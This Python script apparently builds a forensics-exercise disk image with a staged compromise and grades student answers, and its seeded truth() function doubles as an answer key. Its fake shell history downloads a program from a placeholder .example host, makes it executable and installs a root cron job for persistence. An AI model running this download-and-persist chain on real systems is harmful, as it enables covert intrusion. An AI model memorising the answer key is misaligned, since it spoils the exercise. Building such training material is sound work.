"""Builds a disk image for the forensics station and checks the answers."""
import csv
import datetime as dt
import hashlib
import os
import random
import subprocess
import tempfile
import zipfile

QUESTIONS = {
    "sha256": "SHA-256 of image.dd, taken before you open it",
    "download_domain": "Domain the suspicious program was downloaded from",
    "disguised_file": "Full path of the file whose extension does not match its content",
    "deleted_file": "Name (not path) of the deleted text file",
    "access_code": "Access code written in the deleted file",
    "persistence_file": "Full path of the file that makes the program start again by itself",
}


def truth(n):
    r = random.Random(f"evidence {n}")
    user = r.choice(["ravi", "meera", "arjun", "lata"])
    return {
        "user": user,
        "download_domain": r.choice(["files-mirror", "sync-host", "quick-tools"]) + f"{r.randint(10, 99)}.example",
        "disguised_file": f"/home/{user}/pictures/{r.choice(['holiday', 'family', 'beach'])}{r.randint(1, 9)}.jpg",
        "deleted_file": f"{r.choice(['notes', 'handoff', 'transfer'])}{r.randint(1, 9)}.txt",
        "access_code": f"{r.choice(['KITE', 'LOTUS', 'RIVER'])}-{r.randint(1000, 9999)}",
        "persistence_file": "/etc/cron.d/" + r.choice(["sysstat-sync", "logrotate2", "apt-refresh"]),
    }


def build(n, out):
    t = truth(n)
    home = f"home/{t['user']}"
    start = dt.datetime(2026, 11, 3, 21, 4, tzinfo=dt.timezone.utc).timestamp()
    with tempfile.TemporaryDirectory() as d:
        clock = [start]

        def put(path, data):
            p = os.path.join(d, path)
            os.makedirs(os.path.dirname(p), exist_ok=True)
            with open(p, "wb") as f:
                f.write(data if isinstance(data, bytes) else data.encode())
            clock[0] += 260
            os.utime(p, (clock[0], clock[0]))

        put(f"{home}/documents/budget.csv", "month,amount\nOct,41200\nNov,39800\n")
        put(f"{home}/pictures/logo.png", b"\x89PNG\r\n\x1a\n" + bytes(200))
        put("tmp/.cache/updater", "#!/bin/sh\n# harmless stand-in for the malicious program\nexit 0\n")
        put(t["persistence_file"][1:], "*/15 * * * * root /tmp/.cache/updater\n")
        z = os.path.join(d, "z")
        with zipfile.ZipFile(z, "w") as f:
            f.writestr("customers.csv", "name,phone\nTest Person,0000000000\n")
        with open(z, "rb") as f:
            put(t["disguised_file"][1:], f.read())
        os.remove(z)
        put(f"{home}/{t['deleted_file']}", f"Upload the photo to the usual place.\nAccess code: {t['access_code']}\nDelete this after reading.\n")
        put(f"{home}/.bash_history", f"ls\ncurl -s http://{t['download_domain']}/updater -o /tmp/.cache/updater\nchmod +x /tmp/.cache/updater\n"
            f"sudo cp job {t['persistence_file']}\nzip /tmp/c.zip customers.csv\nmv /tmp/c.zip {t['disguised_file']}\nrm ~/{t['deleted_file']}\n")
        if os.path.exists(out):
            os.remove(out)
        # ext2, because it keeps a deleted file's block list, so the file can be recovered.
        subprocess.run(["mke2fs", "-q", "-t", "ext2", "-d", d, out, "8M"], check=True)
        subprocess.run(["debugfs", "-w", "-R", f"rm /{home}/{t['deleted_file']}", out], check=True, stderr=subprocess.DEVNULL)


def sha256(path):
    with open(path, "rb") as f:
        return hashlib.file_digest(f, "sha256").hexdigest()


def grade(n, folder):
    t = truth(n)
    with open(os.path.join(folder, "original.sha256")) as f:
        t["sha256"] = f.read().strip()
    if sha256(os.path.join(folder, "image.dd")) != t["sha256"]:
        print("WARNING image.dd has changed since it was created. In a real case the evidence would be challenged: work on a copy.")
    with open(os.path.join(folder, "answers.csv"), newline="", encoding="utf-8-sig") as f:
        got = {row["question"].strip(): (row["answer"] or "").strip() for row in csv.DictReader(f)}
    right = 0
    for q in QUESTIONS:
        ok = got.get(q, "").lower() == t[q].lower()
        right += ok
        print(f"{'CORRECT' if ok else 'WRONG  '} {q}")
    print(f"\nEvidence {n}: {right} of {len(QUESTIONS)} answers correct.")
    return right
